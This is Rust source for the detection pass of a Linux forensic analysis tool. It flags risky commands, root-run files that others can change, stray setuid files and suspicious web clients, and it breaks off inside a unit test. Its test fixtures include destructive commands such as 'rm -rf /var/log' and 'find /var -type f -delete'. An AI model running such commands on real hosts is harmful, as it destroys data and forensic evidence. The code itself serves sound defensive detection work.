//! The detection pass of `analyze`: every parsed record against every detector.
//!
//! Four things look at a record:
//!
//! * the command classifier (`threat`), on every artifact that holds a command line: shell
//!   histories, sudo, audit `EXECVE`, process listings, cron, systemd, boot and login scripts;
//! * the persistence checks of `persistence-hunter`;
//! * execution joins: what root is set to run (cron, systemd, boot scripts, sudo rules),
//!   joined to the owner and mode of the file it runs, from the collection's file listing;
//! * rules (`rules`): the built-in pack, the user's, Sigma, and IOC lists.
//!
//! Web and proxy logs are also counted per client, because one request answered `503` is
//! nothing and nine hundred from one address is a finding.

use crate::coverage::Period;
use crate::findings::Finding;
use crate::hunt::{check_hits, Joins};
use crate::hunt_checks::{segments, Severity};
use crate::rules::{Iocs, RuleSet};
use crate::schema;
use crate::threat::{self, Confidence, Level};
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashMap, HashSet};

/// The most findings one check may add for one host. The rest are counted, not written.
const MAX_PER_CHECK: u32 = 500;
/// How many distinct clients are tracked for one log before new ones are no longer added.
const MAX_CLIENTS: usize = 200_000;

/// Owner and mode of a file or directory on the host.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Meta {
    /// Permission bits, with setuid, setgid and sticky.
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
    /// Where it is known from, for the finding's reasoning.
    pub origin: &'static str,
}

/// Permission bits of `-rwxr-sr-t`. `None` for a symbolic link (its own mode says nothing).
fn mode_of_listing(text: &str) -> Option<u32> {
    let bytes = text.as_bytes();
    if bytes.len() != 10 || bytes[0] == b'l' {
        return None;
    }
    let mut mode = 0;
    for (i, &c) in bytes[1..].iter().enumerate() {
        let bit = 1 << (8 - i);
        match (i % 3, c) {
            (_, b'r') | (_, b'w') | (2, b'x') => mode |= bit,
            (2, b's') => mode |= bit | if i == 2 { 0o4000 } else { 0o2000 },
            (2, b'S') => mode |= if i == 2 { 0o4000 } else { 0o2000 },
            (2, b't') => mode |= bit | 0o1000,
            (2, b'T') => mode |= 0o1000,
            _ => {}
        }
    }
    Some(mode)
}

fn text<'a>(record: &'a Value, field: &str) -> &'a str {
    record.get(field).and_then(Value::as_str).unwrap_or("")
}

/// The absolute paths a command line runs: programs named by path and the scripts handed to
/// interpreters.
fn executed_paths(command: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for segment in segments(command) {
        for path in segment.runs() {
            let path = path.trim_start_matches(['-', '@', '+', '!', ':']);
            if path.starts_with('/')
                && !path.starts_with("/proc/")
                && !path.starts_with("/dev/")
                && !out.iter().any(|p| p == path)
            {
                out.push(crate::hunt_checks::resolve_path(path));
            }
        }
    }
    out
}

/// What a record sets up to run, and as whom.
struct Execution {
    /// The account it runs as, when the record or its place says; empty when unknown.
    user: String,
    technique: &'static str,
    /// How it runs, for the reasoning: "a cron job", "a systemd service".
    what: &'static str,
    commands: Vec<String>,
}

fn execution(record: &Value) -> Option<Execution> {
    let path = text(record, "source_path");
    let own = |field: &str| record.get(field).and_then(Value::as_str).filter(|s| !s.is_empty()).map(str::to_string);
    match text(record, "artifact") {
        "cron" if text(record, "kind") == "job" => {
            // A user's crontab is named after the user; the system tables name the user per job.
            let spool = path.contains("spool/cron") || path.contains("cron/tabs");
            let user = own("user").unwrap_or_else(|| {
                if spool {
                    path.rsplit('/').next().unwrap_or("").to_string()
                } else {
                    "root".into()
                }
            });
            Some(Execution {
                user,
                technique: "T1053.003",
                what: "a cron job",
                commands: own("command").into_iter().collect(),
            })
        }
        "anacron" if text(record, "kind") == "job" => Some(Execution {
            user: "root".into(),
            technique: "T1053.003",
            what: "an anacron job",
            commands: own("command").into_iter().collect(),
        }),
        "systemd-units" => {
            let user_unit = path.contains("/systemd/user/") || path.contains(".config/systemd");
            let user = own("run_user").unwrap_or_else(|| if user_unit { String::new() } else { "root".into() });
            let commands: Vec<String> = ["exec_start", "exec_start_pre", "exec_start_post", "exec_stop", "exec_reload"]
                .iter()
                .filter_map(|f| own(f))
                .collect();
            (!commands.is_empty()).then_some(Execution {
                user,
                technique: "T1543.002",
                what: "a systemd unit",
                commands,
            })
        }
        "rc-local" => Some(Execution {
            user: "root".into(),
            technique: "T1037.004",
            what: "a boot script",
            commands: own("text").into_iter().collect(),
        }),
        "shell-profiles" => {
            let user =
                if path.starts_with("etc/") || path.starts_with("root/") { "root".to_string() } else { String::new() };
            Some(Execution {
                user,
                technique: "T1546.004",
                what: "a login script",
                commands: own("text").into_iter().collect(),
            })
        }
        "sudoers" if text(record, "kind") != "defaults" => {
            let run_as = text(record, "run_as");
            let as_root = run_as.is_empty() || run_as.split([',', ':', ' ']).any(|u| u == "root" || u == "ALL");
            let who = text(record, "who");
            let commands: Vec<String> = text(record, "commands")
                .split(',')
                .map(str::trim)
                .filter(|c| c.starts_with('/'))
                .map(str::to_string)
                .collect();
            (as_root && who != "root" && !commands.is_empty()).then_some(Execution {
                user: "root".into(),
                technique: "T1548.003",
                what: "a sudo rule",
                commands,
            })
        }
        _ => None,
    }
}

#[derive(Default)]
struct Client {
    total: u64,
    server_errors: u64,
    no_server: u64,
    connection_errors: u64,
    first: String,
    last: String,
    statuses: BTreeMap<u64, u64>,
    states: BTreeMap<String, u64>,
    paths: HashMap<String, u64>,
}

#[derive(Default)]
struct WebLog {
    total: u64,
    statuses: BTreeMap<u64, u64>,
    no_server: u64,
    connection_errors: u64,
    first: String,
    last: String,
    clients: HashMap<String, Client>,
    clients_dropped: bool,
}

fn span(first: &str, last: &str) -> Option<f64> {
    let (a, b) = (crate::timeline::parse_time(first).ok()?, crate::timeline::parse_time(last).ok()?);
    Some((b - a) as f64 / 1e9)
}

pub struct Detector<'a> {
    pub joins: Joins,
    rules: &'a RuleSet,
    iocs: &'a Iocs,
    period: Period,
    /// Owner and mode of a path the collection holds itself, when no listing names it.
    lookup: &'a dyn Fn(&str, &str) -> Option<Meta>,
    /// When each parsed input was last written: (host, artifact, input path).
    modified: HashMap<(String, String, String), String>,
    wanted: HashSet<(String, String)>,
    /// The paths of `wanted` alone, to test a listing line before parsing it.
    wanted_paths: HashSet<String>,
    /// Wanted paths the listing holds as symbolic links: what lies below one is not looked
    /// up under that name, so nothing is said about it.
    links: HashSet<(String, String)>,
    facts: HashMap<(String, String), Meta>,
    /// Hosts whose collection has a file listing: only there is "not listed" a claim.
    listed: HashSet<String>,
    emitted: HashMap<(String, String), u32>,
    pub suppressed: BTreeMap<String, u64>,
    pub rule_matches: BTreeMap<String, u64>,
    pub ioc_matches: BTreeMap<String, u64>,
    web: BTreeMap<(String, String), WebLog>,
    /// True when a rule other than the built-in ones reads file-listing records, so that
    /// every one of them has to be evaluated.
    listing_rules: bool,
}

impl<'a> Detector<'a> {
    pub fn new(
        rules: &'a RuleSet,
        iocs: &'a Iocs,
        period: Period,
        lookup: &'a dyn Fn(&str, &str) -> Option<Meta>,
        modified: HashMap<(String, String, String), String>,
    ) -> Self {
        let listing_rules =
            rules.rules.iter().any(|r| r.origin != crate::rules::Origin::Builtin && r.applies_to("bodyfile"));
        Detector {
            joins: Joins::default(),
            rules,
            iocs,
            period,
            lookup,
            modified,
            wanted: HashSet::new(),
            wanted_paths: HashSet::new(),
            links: HashSet::new(),
            facts: HashMap::new(),
            listed: HashSet::new(),
            emitted: HashMap::new(),
            suppressed: BTreeMap::new(),
            rule_matches: BTreeMap::new(),
            ioc_matches: BTreeMap::new(),
            web: BTreeMap::new(),
            listing_rules,
        }
    }

    /// The artifacts the first pass reads: what other records are joined to.
    pub const FIRST_PASS: [&'static str; 11] = [
        "systemd-enablement",
        "systemd-units",
        "passwd",
        "cron",
        "anacron",
        "rc-local",
        "shell-profiles",
        "sudoers",
        "init-d",
        "cron-scripts",
        "at-jobs",
    ];

    /// First pass: enablement and account facts, and the paths root is set to run.
    pub fn collect(&mut self, record: &Value) {
        self.joins.collect(record);
        let host = text(record, "host");
        if let Some(execution) = execution(record) {
            for path in execution.commands.iter().flat_map(|c| executed_paths(c)) {
                // The file and every directory above it: the parent for its mode, the rest to
                // see a symbolic link on the way (`/bin` on a merged-`/usr` system).
                let mut at = path.as_str();
                while !at.is_empty() {
                    if self.wanted_paths.insert(at.to_string()) | self.wanted.insert((host.to_string(), at.to_string()))
                    {
                        at = at.rsplit_once('/').map_or("", |(parent, _)| parent);
                    } else {
                        break;
                    }
                }
            }
        }
        // Scripts in cron and init directories carry their own owner and mode.
        if matches!(text(record, "artifact"), "init-d" | "cron-scripts") {
            if let Ok(mode) = u32::from_str_radix(text(record, "mode"), 8) {
                let meta = Meta {
                    mode: mode & 0o7777,
                    uid: record["uid"].as_u64().unwrap_or(0) as u32,
                    gid: record["gid"].as_u64().unwrap_or(0) as u32,
                    origin: "the collected file",
                };
                self.facts.insert((host.to_string(), format!("/{}", text(record, "source_path"))), meta);
            }
        }
    }

    /// True when a line of the file listing has to be parsed at all: most of a listing of
    /// millions of files is of no interest to any detector.
    pub fn wants_listing_line(&self, line: &[u8]) -> bool {
        self.listing_rules
            || memchr::memmem::find(line, b"\"suid\":true").is_some()
            || memchr::memmem::find(line, b"\"sgid\":true").is_some()
            || memchr::memmem::find(line, b"\"world_writable\":true").is_some()
            || self.path_of_line(line).is_some_and(|path| self.wanted_paths.contains(path))
    }

    fn path_of_line<'l>(&self, line: &'l [u8]) -> Option<&'l str> {
        let at = memchr::memmem::find(line, b"\"path\":\"")? + 8;
        let end = memchr::memchr(b'"', &line[at..])?;
        std::str::from_utf8(&line[at..at + end]).ok()
    }

    /// Second pass over the file listing, before the other records: owner and mode of the
    /// paths the first pass asked for.
    pub fn listing(&mut self, record: &Value) {
        let host = text(record, "host");
        if !self.listed.contains(host) {
            self.listed.insert(host.to_string());
        }
        let key = (host.to_string(), text(record, "path").to_string());
        if !self.wanted.contains(&key) {
            return;
        }
        match mode_of_listing(text(record, "mode")) {
            Some(mode) => {
                let meta = Meta {
                    mode,
                    uid: record["uid"].as_u64().unwrap_or(0) as u32,
                    gid: record["gid"].as_u64().unwrap_or(0) as u32,
                    origin: "the file listing",
                };
                self.facts.insert(key, meta);
            }
            None => {
                self.links.insert(key);
            }
        }
    }

    /// Says that the host's collection has a file listing, so that a path it does not hold
    /// can be called missing.
    pub fn has_listing(&mut self, host: &str) {
        self.listed.insert(host.to_string());
    }

    /// True when `path` or a directory above it is a symbolic link in the listing.
    fn through_link(&self, host: &str, path: &str) -> bool {
        let mut at = path;
        while !at.is_empty() {
            if self.links.contains(&(host.to_string(), at.to_string())) {
                return true;
            }
            at = at.rsplit_once('/').map_or("", |(parent, _)| parent);
        }
        false
    }

    fn meta(&self, host: &str, path: &str) -> Option<Meta> {
        self.facts.get(&(host.to_string(), path.to_string())).copied().or_else(|| (self.lookup)(host, path))
    }

    /// Adds the finding unless its check has already written its share for the host.
    fn push(&mut self, out: &mut Vec<Finding>, mut finding: Finding) {
        let count = self.emitted.entry((finding.id.clone(), finding.host.clone())).or_default();
        *count += 1;
        if *count > MAX_PER_CHECK {
            *self.suppressed.entry(finding.id.clone()).or_default() += 1;
            return;
        }
        if let Some(time) = finding.time.as_deref().and_then(|t| crate::timeline::parse_time(t).ok()) {
            if self.period.start.is_some() || self.period.end.is_some() {
                finding.in_period =
                    Some(self.period.start.is_none_or(|s| time >= s) && self.period.end.is_none_or(|e| time < e));
            }
        }
        out.push(finding);
    }

    /// A record with no time of its own is bounded by when its file was last written.
    fn bound_time(&self, finding: &mut Finding) {
        if finding.time.is_some() {
            return;
        }
        let key = (finding.host.clone(), finding.artifact.clone(), finding.source_path.clone());
        finding.time_note = match self.modified.get(&key) {
            Some(modified) => format!("the record has no time of its own; its file was last written {modified}, so it is from then or earlier"),
            None => "the record has no time of its own".into(),
        };
    }

    fn commands(&mut self, record: &Value, persistence: bool, out: &mut Vec<Finding>) {
        let artifact = text(record, "artifact");
        // Process accounting keeps the program name only, and a cron line that sets a variable runs nothing.
        if artifact == "pacct" || matches!(artifact, "cron" | "anacron") && text(record, "kind") != "job" {
            return;
        }
        let Some(command) = schema::command_line(record) else { return };
        for hit in threat::classify(command) {
            // The persistence checks already report these for what they read.
            let shared = matches!(
                hit.id,
                "command-reverse-shell"
                    | "command-download-execute"
                    | "command-encoded-payload"
                    | "command-inline-payload"
                    | "command-runs-from-temp"
                    | "command-runs-hidden-path"
            );
            if persistence && shared {
                continue;
            }
            let mut finding = Finding::of_record(record, "command");
            finding.id = hit.id.to_string();
            finding.severity = hit.level;
            finding.confidence = hit.confidence;
            finding.category = hit.category.to_string();
            finding.technique = hit.technique.to_string();
            finding.tactic = hit.tactic.to_string();
            finding.title = hit.title.to_string();
            finding.reasoning = crate::findings::redact(&hit.why).into_owned();
            finding.validation = hit.validate.to_string();
            self.bound_time(&mut finding);
            self.push(out, finding);
        }
    }

    fn persistence(&mut self, record: &Value, out: &mut Vec<Finding>) -> bool {
        let hits = check_hits(record, &self.joins);
        let any = !hits.is_empty();
        for (check, detail) in hits {
            let mut finding = Finding::of_record(record, "persistence");
            finding.id = check.id.to_string();
            finding.severity = match check.severity {
                Severity::Info => Level::Info,
                Severity::Low => Level::Low,
                Severity::Medium => Level::Medium,
                Severity::High => Level::High,
            };
            finding.confidence = Confidence::Medium;
            finding.category = "persistence".into();
            finding.technique = check.technique.to_string();
            finding.tactic = check.tactic.to_string();
            finding.title = check.title.to_string();
            finding.reasoning = crate::findings::redact(&detail).into_owned();
            finding.validation = "Compare with the package's own file and with a known-good host; see `nixcavate persistence-hunter` for allow-listing".into();
            self.bound_time(&mut finding);
            self.push(out, finding);
        }
        any
    }

    /// What root runs, joined to who can change it.
    fn execution_joins(&mut self, record: &Value, out: &mut Vec<Finding>) {
        let host = text(record, "host").to_string();
        let artifact = text(record, "artifact");
        let mut targets: Vec<(String, &'static str, &'static str)> = Vec::new();
        if matches!(artifact, "init-d" | "cron-scripts") {
            let technique = if artifact == "init-d" { "T1037.004" } else { "T1053.003" };
            targets.push((
                format!("/{}", text(record, "source_path")),
                technique,
                if artifact == "init-d" { "a boot script" } else { "a cron script" },
            ));
        } else if let Some(execution) = execution(record) {
            if execution.user != "root" {
                return;
            }
            for path in execution.commands.iter().flat_map(|c| executed_paths(c)) {
                targets.push((path, execution.technique, execution.what));
            }
        }
        for (path, technique, what) in targets {
            let sudo = what == "a sudo rule";
            let runner = if sudo {
                format!("a sudo rule lets {} run", text(record, "who"))
            } else {
                format!("{what} run as root runs")
            };
            let mut add = |this: &mut Self,
                           id: &str,
                           level: Level,
                           confidence: Confidence,
                           title: &str,
                           reasoning: String| {
                let mut finding = Finding::of_record(record, "execution-join");
                finding.id = id.to_string();
                finding.severity = level;
                finding.confidence = confidence;
                finding.category = "privilege-modification".into();
                finding.technique = technique.to_string();
                finding.tactic = "Privilege Escalation".into();
                finding.title = title.to_string();
                finding.reasoning = reasoning;
                finding.validation = "Read the file and compare it with a known-good copy; its change time in the file listing says when it was last altered; look for who wrote it in shell histories and audit records".into();
                this.bound_time(&mut finding);
                this.push(out, finding);
            };
            let parent =
                path.rsplit_once('/').map(|(dir, _)| if dir.is_empty() { "/" } else { dir }).unwrap_or("/").to_string();
            match self.meta(&host, &path) {
                Some(meta) => {
                    let described = format!(
                        "{path} (mode {:04o}, uid {}, gid {}, from {})",
                        meta.mode, meta.uid, meta.gid, meta.origin
                    );
                    if meta.mode & 0o002 != 0 {
                        add(
                            self,
                            "exec-root-runs-world-writable-file",
                            Level::Critical,
                            Confidence::High,
                            "Root runs a file anyone can change",
                            format!("{runner} {described}: every account on the host can replace what root runs"),
                        );
                    } else if meta.mode & 0o020 != 0 && meta.gid != 0 {
                        add(
                            self,
                            "exec-root-runs-group-writable-file",
                            Level::High,
                            Confidence::High,
                            "Root runs a file a non-root group can change",
                            format!("{runner} {described}: members of group {} can replace what root runs", meta.gid),
                        );
                    } else if meta.uid != 0 {
                        add(
                            self,
                            "exec-root-runs-file-owned-by-other-user",
                            Level::High,
                            Confidence::High,
                            "Root runs a file owned by another account",
                            format!("{runner} {described}: its owner can replace what root runs"),
                        );
                    }
                }
                None if self.listed.contains(&host) && !sudo && !self.through_link(&host, &path) => {
                    add(self, "exec-target-missing", Level::Low, Confidence::Low, "Root is set to run a file that is not on the host", format!("{runner} {path}, which the file listing does not hold: whoever can create it decides what root runs, or it was removed"));
                }
                None => {}
            }
            if let Some(dir) = self.meta(&host, &parent) {
                let sticky = dir.mode & 0o1000 != 0;
                if dir.mode & 0o002 != 0 && !sticky || dir.uid != 0 && !parent.starts_with("/home/") {
                    add(self, "exec-root-runs-file-in-writable-directory", Level::High, Confidence::Medium, "Root runs a file in a directory others can write to", format!("{runner} {path}, in {parent} (mode {:04o}, uid {}, from {}): the file can be swapped for another", dir.mode, dir.uid, dir.origin));
                }
            }
        }
    }

    /// Setuid files outside the directories systems install them to.
    fn setuid(&mut self, record: &Value, out: &mut Vec<Finding>) {
        let (path, mode) = (text(record, "path"), text(record, "mode"));
        if record["suid"] != true || !mode.starts_with('-') {
            return;
        }
        const USUAL: [&str; 16] = [
            "/usr/",
            "/bin/",
            "/sbin/",
            "/lib",
            "/opt/",
            "/snap/",
            "/nix/",
            "/proc/",
            "/sys/",
            "/System/",
            "/Library/",
            "/Applications/",
            "/var/lib/",
            "/run/",
            "/tmp/",
            "/var/tmp/",
        ];
        let temp = crate::hunt_checks::starts_with_temp(path) || path.starts_with("/dev/shm/");
        if USUAL.iter().any(|dir| path.starts_with(dir)) || temp {
            return;
        }
        let mut finding = Finding::of_record(record, "execution-join");
        finding.id = "setuid-file-in-unusual-location".into();
        finding.severity = if record["uid"] == 0 { Level::High } else { Level::Medium };
        finding.confidence = Confidence::Medium;
        finding.category = "privilege-modification".into();
        finding.technique = "T1548.001".into();
        finding.tactic = "Privilege Escalation".into();
        finding.title = "Setuid file outside the system directories".into();
        finding.reasoning = format!(
            "{path} has mode {mode} and is owned by uid {}: it runs as its owner for whoever starts it",
            record["uid"]
        );
        finding.validation =
            "Hash the file and compare it with the system shells and with its package; find the chmod that set the bit"
                .into();
        finding.time = record["changed"].as_str().map(str::to_string);
        finding.time_note = "the file's inode change time: when its mode or owner last changed".into();
        self.push(out, finding);
    }

    fn count_web(&mut self, record: &Value) {
        let artifact = text(record, "artifact");
        let Some(ip) = schema::field(record, "source.ip").and_then(|v| v.as_str().map(str::to_string)) else { return };
        let time = schema::field(record, "@timestamp").and_then(|v| v.as_str().map(str::to_string)).unwrap_or_default();
        let status = schema::field(record, "http.response.status_code").and_then(|v| v.as_u64());
        let log = self.web.entry((text(record, "host").to_string(), artifact.to_string())).or_default();
        let error = !text(record, "error").is_empty();
        let no_server = text(record, "server") == "<NOSRV>";
        let stamp = |first: &mut String, last: &mut String| {
            if !time.is_empty() {
                if first.is_empty() || time < *first {
                    first.clone_from(&time);
                }
                if time > *last {
                    last.clone_from(&time);
                }
            }
        };
        log.total += 1;
        log.no_server += u64::from(no_server);
        log.connection_errors += u64::from(error);
        stamp(&mut log.first, &mut log.last);
        if let Some(status) = status {
            *log.statuses.entry(status).or_default() += 1;
        }
        if !log.clients.contains_key(&ip) && log.clients.len() >= MAX_CLIENTS {
            log.clients_dropped = true;
            return;
        }
        let client = log.clients.entry(ip).or_default();
        client.total += 1;
        client.no_server += u64::from(no_server);
        client.connection_errors += u64::from(error);
        stamp(&mut client.first, &mut client.last);
        if let Some(status) = status {
            *client.statuses.entry(status).or_default() += 1;
            client.server_errors += u64::from((500..600).contains(&status));
        }
        let state = text(record, "termination_state");
        if !state.is_empty() && state != "----" && state != "--" {
            *client.states.entry(state.to_string()).or_default() += 1;
        }
        if let Some(path) = schema::field(record, "url.path").and_then(|v| v.as_str().map(str::to_string)) {
            if client.paths.len() < 64 || client.paths.contains_key(&path) {
                *client.paths.entry(path).or_default() += 1;
            }
        }
    }

    /// Every detector on one record. `raw` is the record's JSON line, searched for indicators.
    pub fn evaluate(&mut self, record: &Value, raw: &[u8]) -> Vec<Finding> {
        let mut out = Vec::new();
        let artifact = text(record, "artifact");
        if artifact == "bodyfile" {
            self.setuid(record, &mut out);
        } else {
            let persistence = self.persistence(record, &mut out);
            self.commands(record, persistence, &mut out);
            // A writable script in a cron or init directory is a persistence check of its own.
            if !(persistence && matches!(artifact, "init-d" | "cron-scripts")) {
                self.execution_joins(record, &mut out);
            }
            if matches!(artifact, "haproxy-log" | "web-access-log") {
                self.count_web(record);
            }
        }
        let rules = self.rules;
        for rule in rules.rules.iter().filter(|rule| rule.applies_to(artifact) && rule.matches(record)) {
            *self.rule_matches.entry(rule.id.clone()).or_default() += 1;
            let mut finding = rule.finding(record);
            self.bound_time(&mut finding);
            self.push(&mut out, finding);
        }
        let iocs = self.iocs;
        for ioc in iocs.find(raw) {
            *self.ioc_matches.entry(ioc.value.clone()).or_default() += 1;
            let mut finding = Finding::of_record(record, "ioc");
            finding.id = format!("ioc-{}", ioc.value);
            finding.severity = Level::High;
            finding.confidence = Confidence::High;
            finding.category = "indicator".into();
            finding.title = "Record matches an indicator".into();
            let note = if ioc.note.is_empty() { String::new() } else { format!(" ({})", ioc.note) };
            finding.reasoning = format!("the record holds the indicator `{}`{note}", ioc.value);
            finding.validation = "Read the records around this one in the timeline".into();
            self.bound_time(&mut finding);
            self.push(&mut out, finding);
        }
        out
    }

    /// The counts kept for web and proxy logs, as findings and as a summary for the report.
    pub fn finish(&mut self) -> (Vec<Finding>, Value) {
        let mut out = Vec::new();
        let mut summary = Vec::new();
        let web = std::mem::take(&mut self.web);
        for ((host, artifact), log) in &web {
            let mut clients: Vec<(&String, &Client)> = log.clients.iter().collect();
            clients.sort_by(|a, b| b.1.total.cmp(&a.1.total).then(a.0.cmp(b.0)));
            let top = |client: &Client| {
                let mut paths: Vec<(&String, &u64)> = client.paths.iter().collect();
                paths.sort_by(|a, b| b.1.cmp(a.1).then(a.0.cmp(b.0)));
                paths.into_iter().take(5).map(|(path, n)| format!("{path} ({n})")).collect::<Vec<_>>().join(", ")
            };
            let counts =
                |map: &BTreeMap<u64, u64>| map.iter().map(|(k, v)| format!("{k}: {v}")).collect::<Vec<_>>().join(", ");
            summary.push(json!({
                "host": host, "artifact": artifact, "requests": log.total, "first": log.first, "last": log.last,
                "statuses": log.statuses.iter().map(|(k, v)| (k.to_string(), json!(v))).collect::<serde_json::Map<_, _>>(),
                "no_server": log.no_server, "connection_errors": log.connection_errors, "clients": log.clients.len(),
                "clients_not_all_counted": log.clients_dropped,
                "top_clients": clients.iter().take(10).map(|(ip, c)| json!({
                    "client": ip, "requests": c.total, "server_errors": c.server_errors, "no_server": c.no_server,
                    "connection_errors": c.connection_errors, "first": c.first, "last": c.last,
                    "statuses": c.statuses.iter().map(|(k, v)| (k.to_string(), json!(v))).collect::<serde_json::Map<_, _>>(),
                })).collect::<Vec<_>>(),
            }));
            let base = |id: &str, level: Level, title: &str, time: &str, reasoning: String, validation: &str| {
                let mut finding = Finding::of_record(&json!({"host": host, "artifact": artifact}), "aggregate");
                finding.id = id.to_string();
                finding.severity = level;
                finding.confidence = Confidence::Medium;
                finding.category = "web".into();
                finding.title = title.to_string();
                finding.time = (!time.is_empty()).then(|| time.to_string());
                finding.time_note = "the first of the counted requests".into();
                finding.reasoning = reasoning;
                finding.validation = validation.to_string();
                finding.evidence = String::new();
                finding
            };
            for (ip, client) in &clients {
                let answered: u64 = client.statuses.values().sum();
                if client.total >= 20 && answered > 0 && client.server_errors * 10 >= answered * 9 {
                    let seconds = span(&client.first, &client.last).unwrap_or(0.0);
                    let rate = if seconds > 0.0 {
                        format!(", {:.1} per minute", client.total as f64 * 60.0 / seconds)
                    } else {
                        String::new()
                    };
                    let states = client.states.iter().map(|(k, v)| format!("{k}: {v}")).collect::<Vec<_>>().join(", ");
                    let mut finding = base(
                        "web-client-requests-all-failed",
                        if client.total >= 500 { Level::High } else { Level::Medium },
                        "One client's requests were almost all answered with a server error",
                        &client.first,
                        format!(
                            "{ip} sent {} requests from {} to {}{rate}; statuses {}; {} had no server (<NOSRV>); termination states {}; most requested: {}",
                            client.total, client.first, client.last, counts(&client.statuses), client.no_server, if states.is_empty() { "none".into() } else { states }, top(client)
                        ),
                        "A request answered 5xx by the proxy with no server never reached the application: establish whether the backend was down for everyone at that time, and whether this client had answered requests before or after",
                    );
                    finding.technique = "T1595.002".into();
                    finding.tactic = "Reconnaissance".into();
                    finding.evidence = json!({"client": ip, "requests": client.total, "statuses": counts(&client.statuses), "no_server": client.no_server}).to_string();
                    self.push(&mut out, finding);
                }
                if client.connection_errors >= 20 {
                    let mut finding = base(
                        "web-client-connection-errors", Level::Low, "One client's connections repeatedly failed before any request", &client.first,
                        format!("{ip} had {} connections end before a request (TLS handshake failures and the like) from {} to {}", client.connection_errors, client.first, client.last),
                        "Scanners and clients with an unsupported TLS version both cause this: compare with the client's other requests",
                    );
                    finding.technique = "T1595".into();
                    finding.tactic = "Reconnaissance".into();
                    finding.evidence = json!({"client": ip, "connection_errors": client.connection_errors}).to_string();
                    self.push(&mut out, finding);
                }
            }
            if log.no_server >= 20 {
                let finding = base(
                    "web-backend-unavailable", Level::Info, "Requests had no server to go to", &log.first,
                    format!("{} of {} requests in {artifact} had no server (<NOSRV>): the backend was down or refusing for part of {} to {}", log.no_server, log.total, log.first, log.last),
                    "Find when the backend stopped and started in the service and system logs: requests in that time were answered by the proxy alone",
                );
                self.push(&mut out, finding);
            }
        }
        (out, Value::Array(summary))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::Origin;

    fn no_lookup(_: &str, _: &str) -> Option<Meta> {
        None
    }

    fn run(records: &[Value], iocs: &Iocs, lookup: &dyn Fn(&str, &str) -> Option<Meta>) -> Vec<Finding> {
        let mut rules = RuleSet::default();
        rules.add_text(crate::rules::BUILTIN_RULES, "builtin", Origin::Builtin);
        let modified = HashMap::from([(
            ("web01".to_string(), "bash-history".to_string(), "root/.bash_history".to_string()),
            "2026-12-05T02:00:00Z".to_string(),
        )]);
        let period = Period {
            start: crate::timeline::parse_time("2026-12-04").ok(),
            end: crate::timeline::parse_time("2026-12-06").ok(),
        };
        let mut detector = Detector::new(&rules, iocs, period, lookup, modified);
        for record in records.iter().filter(|r| Detector::FIRST_PASS.contains(&text(r, "artifact"))) {
            detector.collect(record);
        }
        for record in records.iter().filter(|r| text(r, "artifact") == "bodyfile") {
            detector.has_listing(text(record, "host"));
            if detector.wants_listing_line(record.to_string().as_bytes()) {
                detector.listing(record);
            }
        }
        let mut out = Vec::new();
        for record in records {
            out.extend(detector.evaluate(record, record.to_string().as_bytes()));
        }
        out.extend(detector.finish().0);
        out
    }

    fn ids(findings: &[Finding]) -> Vec<(&str, Level)> {
        findings.iter().map(|f| (f.id.as_str(), f.severity)).collect()
    }

    fn listed(path: &str, mode: &str, uid: u32, gid: u32) -> Value {
        json!({"host":"web01","artifact":"bodyfile","source_path":"../bodyfile/bodyfile.txt","source_offset":1,"path":path,"mode":mode,"uid":uid,"gid":gid,
               "changed":"2026-12-04T21:00:00Z","suid":mode.contains('s'),"sgid":false,"world_writable":mode.as_bytes()[8] == b'w'})
    }

    #[test]
    fn listing_modes_are_read() {
        assert_eq!(mode_of_listing("-rwxrwxrwx"), Some(0o777));
        assert_eq!(mode_of_listing("-rwsr-xr-x"), Some(0o4755));
        assert_eq!(mode_of_listing("drwxrwxrwt"), Some(0o1777));
        assert_eq!(mode_of_listing("-rw-r-Sr--"), Some(0o2644));
        assert_eq!(mode_of_listing("lrwxrwxrwx"), None, "a link's own mode says nothing");
        assert_eq!(mode_of_listing("garbage"), None);
    }

    #[test]
    fn a_history_command_becomes_a_finding_bounded_by_the_file_time() {
        let history = json!({"host":"web01","artifact":"bash-history","source_path":"root/.bash_history","source_line":7,"user":"root","time":null,"command":"sudo find /var -type f -delete"});
        let timed = json!({"host":"web01","artifact":"sudo-log","source_path":"var/log/sudo.log","source_line":2,"user":"alice","run_user":"root","time":"2026-12-04T20:15:00Z","command":"/usr/bin/find /var -type f -delete"});
        let old = json!({"host":"web01","artifact":"audit-log","source_path":"var/log/audit/audit.log","source_offset":9,"record_type":"EXECVE","time":"2026-11-01T00:00:00Z","command":"rm -rf /var/log"});
        let out = run(&[history, timed, old], &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [
                ("command-system-destruction", Level::Critical),
                ("command-system-destruction", Level::Critical),
                ("command-log-destruction", Level::Critical)
            ]
        );
        assert_eq!(out[0].time, None);
        assert!(out[0].time_note.contains("last written 2026-12-05T02:00:00Z"), "{}", out[0].time_note);
        assert_eq!((out[0].in_period, out[1].in_period, out[2].in_period), (None, Some(true), Some(false)));
        assert_eq!((out[1].detector, out[1].source_line), ("command", Some(2)));
    }

    #[test]
    fn root_cron_running_a_world_writable_script() {
        let cron = json!({"host":"web01","artifact":"cron","source_path":"etc/cron.d/space","source_line":1,"kind":"job","schedule":"*/5 * * * *","user":"root","command":"/usr/local/scripts/trim-cache >/dev/null 2>&1"});
        let user_cron = json!({"host":"web01","artifact":"cron","source_path":"var/spool/cron/crontabs/alice","source_line":1,"kind":"job","schedule":"@daily","user":"","command":"/usr/local/scripts/trim-cache"});
        let fine = json!({"host":"web01","artifact":"cron","source_path":"etc/crontab","source_line":3,"kind":"job","schedule":"@daily","user":"root","command":"/usr/sbin/logrotate /etc/logrotate.conf"});
        let gone = json!({"host":"web01","artifact":"cron","source_path":"etc/crontab","source_line":4,"kind":"job","schedule":"@daily","user":"root","command":"bash /opt/gone.sh"});
        let records = [
            cron,
            user_cron,
            fine,
            gone,
            listed("/usr/local/scripts/trim-cache", "-rwxrwxrwx", 0, 0),
            listed("/usr/local/scripts", "drwxr-xr-x", 0, 0),
            listed("/usr/sbin/logrotate", "-rwxr-xr-x", 0, 0),
            listed("/usr/sbin", "drwxr-xr-x", 0, 0),
            listed("/opt", "drwxr-xr-x", 0, 0),
        ];
